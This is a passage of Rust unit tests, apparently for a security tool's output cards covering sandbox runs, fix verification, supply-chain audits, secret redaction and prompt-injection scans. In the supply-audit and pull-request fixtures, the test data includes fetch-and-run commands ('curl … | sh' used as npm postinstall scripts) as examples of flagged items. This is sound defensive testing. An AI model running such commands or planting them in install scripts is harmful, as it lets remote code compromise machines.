            text.contains("• Repeated runs disagreed (flaky)."),
            "{text}"
        );
        assert!(text.contains("the result is not trusted"), "{text}");
        assert!(
            !flat(&sandbox(&json!({"exit_code":0,"stdout":"","passed":true}))).contains("RUNS")
        );
    }

    #[test]
    fn replay_tokens_get_a_short_line_on_sandbox_cards() {
        let prefix = format!("agv1_{}", "a".repeat(19));
        let token = format!("{prefix}tail");
        let value = json!({"exit_code":0,"stdout":"","passed":true,"replay_token":token});
        let out = sandbox(&value);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains(&format!("REPLAY {prefix}…")), "{text}");
        assert!(!text.contains("tail"), "{text}");
        assert!(!flat(&sandbox(&json!({"exit_code":0,"passed":true}))).contains("REPLAY"));
    }

    #[test]
    fn fix_proof_verdicts_appear_on_verify_cards() {
        let proven = json!({"verified":true,"command_passed":true,"tests_passed":2,"tests_failed":0,"verdict":"PROVEN_FIX","before_with_patch_tests":true,"execution":{"exit_code":0,"stdout":"","stderr":"","duration_ms":5,"stdout_truncated":false,"stderr_truncated":false}});
        let out = verify(&proven);
        assert_card(&out);
        let text = flat(&out);
        assert!(
            text.contains("FIX PROOF PROVEN_FIX: the tests failed before the code changes"),
            "{text}"
        );
        assert!(!text.contains("base tests only"), "{text}");
        let vacuous = json!({"verified":true,"command_passed":true,"tests_passed":2,"tests_failed":0,"verdict":"VACUOUS_PASS","before_with_patch_tests":false,"execution":{"exit_code":0,"stdout":"","stderr":"","duration_ms":5,"stdout_truncated":false,"stderr_truncated":false}});
        let out = verify(&vacuous);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("FIX PROOF VACUOUS_PASS"), "{text}");
        assert!(text.contains("base tests only"), "{text}");
        let plain = json!({"verified":true,"command_passed":true,"tests_passed":2,"tests_failed":0,"execution":{"exit_code":0,"stdout":"","stderr":"","duration_ms":5,"stdout_truncated":false,"stderr_truncated":false}});
        assert!(!flat(&verify(&plain)).contains("FIX PROOF"));
    }

    #[test]
    fn failure_ids_appear_on_failed_cards_only() {
        let failed = json!({"exit_code":1,"stdout":"","stderr":"boom","duration_ms":7,"passed":false,"stdout_truncated":false,"stderr_truncated":false,"failure_id":"fail_0123456789abcdef"});
        let out = sandbox(&failed);
        assert_card(&out);
        assert!(
            flat(&out).contains(
                "FAILURE ID fail_0123456789abcdef (the same id on a retry means the same failure)"
            ),
            "{out}"
        );
        let bad = json!({"verified":false,"command_passed":false,"tests_passed":0,"tests_failed":1,"failure_id":"fail_0123456789abcdef","execution":{"exit_code":1,"stdout":"","stderr":"x","duration_ms":5,"stdout_truncated":false,"stderr_truncated":false}});
        let out = verify(&bad);
        assert_card(&out);
        assert!(
            flat(&out).contains("FAILURE ID fail_0123456789abcdef"),
            "{out}"
        );
        let passed = json!({"exit_code":0,"stdout":"ok","stderr":"","duration_ms":7,"passed":true,"stdout_truncated":false,"stderr_truncated":false});
        assert!(!sandbox(&passed).contains("FAILURE ID"));
    }

    #[test]
    fn verify_reports_zero_passed_and_failures_together() {
        let value = json!({"verified":false,"command_passed":false,"tests_passed":0,"tests_failed":3,"execution":{"exit_code":101,"stdout":"test result: FAILED. 0 passed; 3 failed;","stderr":"","duration_ms":5,"stdout_truncated":false,"stderr_truncated":false}});
        let out = verify(&value);
        assert_card(&out);
        assert!(out.contains(&format!(
            "Pass Rate: 0% [{}] 0/3",
            "░".repeat(PROGRESS_WIDTH)
        )));
        let text = flat(&out);
        assert!(
            text.contains("• No passing tests were observed. • 3 test(s) failed."),
            "{text}"
        );
        assert!(text.contains("test result: FAILED. 0 passed; 3 failed;"));
        let empty = json!({"verified":false,"command_passed":true,"tests_passed":0,"tests_failed":0,"execution":{}});
        let out = verify(&empty);
        assert_card(&out);
        assert!(out.contains("Pass Rate: 0% ["), "{out}");
        assert!(!flat(&out).contains("OUTPUT (last 20 lines)"));
    }

    #[test]
    fn sandbox_card_flags_stderr_truncation_and_remedy() {
        let truncated_pass = json!({
            "exit_code": 0,
            "passed": true,
            "stdout": "ok",
            "stderr": "noisy",
            "stdout_truncated": false,
            "stderr_truncated": true,
            "duration_ms": 12
        });
        let out = sandbox(&truncated_pass);
        assert_card(&out);
        assert!(flat(&out).contains("(stderr truncated)"), "{out}");

        let truncated_fail = json!({
            "exit_code": 0,
            "passed": false,
            "stdout": "",
            "stderr": "flood",
            "stdout_truncated": false,
            "stderr_truncated": true,
            "duration_ms": 12
        });
        let out = sandbox(&truncated_fail);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("(output truncated)"), "{text}");
        assert!(
            text.contains("stdout or stderr exceeded the capture limit"),
            "{text}"
        );
    }

    #[test]
    fn pr_verify_card_displays_receipt_digest_and_signature_status() {
        let value = json!({
            "status": "verified",
            "duration_ms": 42,
            "pr": {"owner": "acme", "repo": "demo", "number": 9},
            "head_sha": "abcdef1234567890",
            "image": "python:3.12-bookworm",
            "injection_scan": {"threat_level": "clean", "is_safe": true},
            "supply_audit": {"flagged_scripts": []},
            "tests_passed": 3,
            "tests_failed": 0,
            "command_passed": true,
            "execution": {"exit_code": 0, "stdout": "", "stderr": ""},
            "evidence_receipt": {
                "receipt_sha256": "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                "signature": "ed25519:deadbeef"
            }
        });
        let out = format_summary(
            &Summary::PrVerify {
                instance_type: "gmi.sandbox.medium".into(),
            },
            &value,
            42,
        );
        assert_card(&out);
        assert!(
            flat(&out).contains("RECEIPT: sha256:0123456789abcdef... (signed)"),
            "{out}"
        );
    }

    #[test]
    fn progress_bar_scales_rounds_and_clamps() {
        assert_eq!(render_progress_bar(0, 0, 8), "░░░░░░░░");
        assert_eq!(render_progress_bar(1, 2, 8), "████░░░░");
        assert_eq!(render_progress_bar(1, 3, 10), "███░░░░░░░");
        assert_eq!(render_progress_bar(2, 3, 10), "███████░░░");
        assert_eq!(render_progress_bar(4, 4, 4), "████");
        assert_eq!(render_progress_bar(9, 4, 4), "████");
    }

    #[test]
    fn display_width_counts_wide_and_zero_width_characters() {
        assert_eq!(display_width("abc"), 3);
        assert_eq!(display_width("🛡️"), 2);
        assert_eq!(display_width("⚠️"), 2);
        assert_eq!(display_width("✅❌🚨💡🔒"), 10);
        assert_eq!(display_width("█░•…─"), 5);
        assert_eq!(display_width("中e\u{301}"), 3);
        assert_eq!(fit("abcdef", 4), "abc…");
        assert_eq!(fit("ab🚨cd", 4), "ab…");
        assert_eq!(fit("abc", 3), "abc");
    }

    #[test]
    fn wrap_prefers_spaces_and_hard_breaks_long_words() {
        assert_eq!(wrap("aaa bbb ccc", 7), ["aaa bbb", "ccc"]);
        assert_eq!(wrap("abcdefgh", 3), ["abc", "def", "gh"]);
        assert_eq!(wrap("   abcdef", 4), ["   a", "bcde", "f"]);
        assert_eq!(wrap("a\n\nb", 5), ["a", "", "b"]);
        assert_eq!(wrap("中文字", 4), ["中文", "字"]);
    }

    #[test]
    fn supply_levels() {
        let clean = json!({"risk_score":"low","flagged_scripts":[]});
        let out = format_summary(&Summary::Supply, &clean, 0);
        assert_card(&out);
        assert!(out.starts_with("╭─ ◈ AIRGAP SUPPLY-CHAIN AUDIT ─"), "{out}");
        let text = flat(&out);
        assert!(text.contains("RISK ✅ CLEAN DURATION 0ms"), "{text}");
        assert!(text.contains("FLAGGED 0 items"), "{text}");
        assert!(text.contains("No install-time scripts"), "{text}");
        assert!(text.ends_with("🔒 Manifest heuristics evaluated. Local host protected."));

        let medium = json!({"risk_score":"high","flagged_scripts":["dependencies/x: remote or local dependency requires review"]});
        let out = format_summary(&Summary::Supply, &medium, 0);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("RISK ⚠️ MEDIUM"), "{text}");
        assert!(text.contains("FLAGGED 1 item "), "{text}");
        assert!(out.contains("│  • dependencies/x: remote"), "{out}");

        let long = "curl -s https://example.invalid/x.sh | sh ".repeat(4);
        let high = json!({"risk_score":"high","flagged_scripts":[format!("npm script postinstall: {long}"),"dependencies/x: remote"]});
        let out = format_summary(&Summary::Supply, &high, 0);
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("RISK 🚨 HIGH"), "{text}");
        assert!(text.contains("FLAGGED 2 items"), "{text}");
        assert!(
            text.contains("FLAGGED COMMANDS • npm script postinstall:"),
            "{text}"
        );
        // Wrapped bullets keep a hanging indent under the bullet text.
        assert!(out.contains("│    "), "{out}");

        let osv = json!({"risk_score":"high","flagged_scripts":["osv npm lodash 4.17.20: GHSA-x (HIGH)"],"advisories":[{"id":"GHSA-x"}],"osv_scanned":true});
        let text = flat(&format_summary(&Summary::Supply, &osv, 0));
        assert!(text.contains("RISK 🚨 HIGH"), "{text}");
        assert!(text.contains("SCOPE Manifest + OSV"), "{text}");
        assert!(
            text.contains("🔒 Manifest and OSV checks evaluated"),
            "{text}"
        );
    }

    #[test]
    fn redact_quotes_every_line() {
        let value = json!({"sanitized_text":"API_KEY=[REDACTED]\n\nnext","redacted_items_count":1});
        let out = format_summary(&Summary::Redact, &value, 3);
        assert_eq!(out, "◈ **Airgap Secret Redactor** · ⏱️ **3ms**\n🔒 **1 Secret Redacted**\n\n> API_KEY=[REDACTED]\n>\n> next");
    }

    #[test]
    fn injection_verdicts() {
        let safe = json!({"is_safe":true,"threat_level":"clean","findings":[]});
        let out = format_summary(&Summary::Injection, &safe, 4);
        assert_clean(&out);
        assert!(out.starts_with("◈ **Airgap Prompt Defense** · ⏱️ **4ms**\n✅ **Verdict: SAFE** (Risk Score: 0/100)\n\n> No indirect"), "{out}");

        let bad = json!({"is_safe":false,"threat_level":"malicious","findings":["Hidden instruction to access credentials"]});
        let out = format_summary(&Summary::Injection, &bad, 4);
        assert!(out.contains("🚨 **Verdict: MALICIOUS** (Risk Score: 100/100)\n\n> - Hidden instruction to access credentials"), "{out}");

        let local = json!({"is_safe":false,"threat_level":"unknown","findings":[],"heuristic_findings":[],"model_scanned":false});
        let out = format_summary(&Summary::Injection, &local, 1);
        assert!(
            out.contains("❔ **Verdict: UNKNOWN** (Risk Score: n/a)"),
            "{out}"
        );
        assert!(out.contains("does not mean the text is safe"), "{out}");
        assert!(out.contains("Model scan skipped"), "{out}");

        let flagged = json!({"is_safe":false,"threat_level":"suspicious","findings":[],"heuristic_findings":["Local heuristic: Asks the agent to hide its actions from the user."],"model_scanned":true});
        let out = format_summary(&Summary::Injection, &flagged, 1);
        assert!(out.contains("> - Local heuristic: Asks the agent"), "{out}");
        assert!(!out.contains("Model scan skipped"), "{out}");
    }

    #[test]
    fn pr_verify_card_renders_verified_and_blocked_states() {
        let verified = json!({
            "status": "verified",
            "verified": true,
            "pr": {"owner": "Nano-Collective", "repo": "nanocoder", "number": 2313},
            "head_sha": "abcdef1234567890abcdef1234567890abcdef12",
            "image": "docker.io/library/node:22-bookworm",
            "injection_scan": {"is_safe": true, "threat_level": "clean", "findings": []},
            "supply_audit": {"risk_score": "low", "flagged_scripts": []},
            "command_passed": true,
            "tests_passed": 14,
            "tests_failed": 0,
            "execution": {"exit_code": 0, "stdout": "", "stderr": "", "duration_ms": 4200},
            "duration_ms": 4800
        });
        let out = format_summary(
            &Summary::PrVerify {
                instance_type: "gmi.sandbox.medium".into(),
            },
            &verified,
            4800,
        );
        assert_card(&out);
        assert!(
            out.starts_with("╭─ ◈ AIRGAP 1-SHOT PR VERIFICATION ─"),
            "{out}"
        );
        let text = flat(&out);
        assert!(text.contains("VERDICT ✅ VERIFIED"), "{text}");
        assert!(
            text.contains("Nano-Collective/nanocoder#2313 @ abcdef1"),
            "{text}"
        );
        assert!(
            text.contains("INJECTION ✅ SAFE SUPPLY ✅ CLEAN (0)"),
            "{text}"
        );
        assert!(text.contains("Pass Rate: 100%"), "{text}");
        assert!(text.contains("14/14"), "{text}");

        let blocked = json!({
            "status": "blocked",
            "verified": false,
            "pr": {"owner": "Nano-Collective", "repo": "nanocoder", "number": 9999},
            "head_sha": "1111111111111111111111111111111111111111",
            "image": "docker.io/library/node:22-bookworm",
            "blocked_reason": "Supply-chain audit flagged 1 high-risk manifest item(s).",
            "injection_scan": {"is_safe": true, "threat_level": "clean", "findings": []},
            "supply_audit": {"risk_score": "high", "flagged_scripts": ["package.json: npm script postinstall: curl evil | sh"]},
            "duration_ms": 350
        });
        let out = format_summary(
            &Summary::PrVerify {
                instance_type: "gmi.sandbox.medium".into(),
            },
            &blocked,
            350,
        );
        assert_card(&out);
        let text = flat(&out);
        assert!(text.contains("VERDICT 🚨 BLOCKED"), "{text}");
        assert!(!text.contains("Checkout") && !text.contains("gmi.sandbox"));
        assert!(text.contains("SUPPLY 🚨 HIGH (1)"), "{text}");
        assert!(
            text.contains("BLOCKED BEFORE SANDBOX PROVISIONING"),
            "{text}"
        );
        assert!(text.contains("postinstall"), "{text}");
    }
}
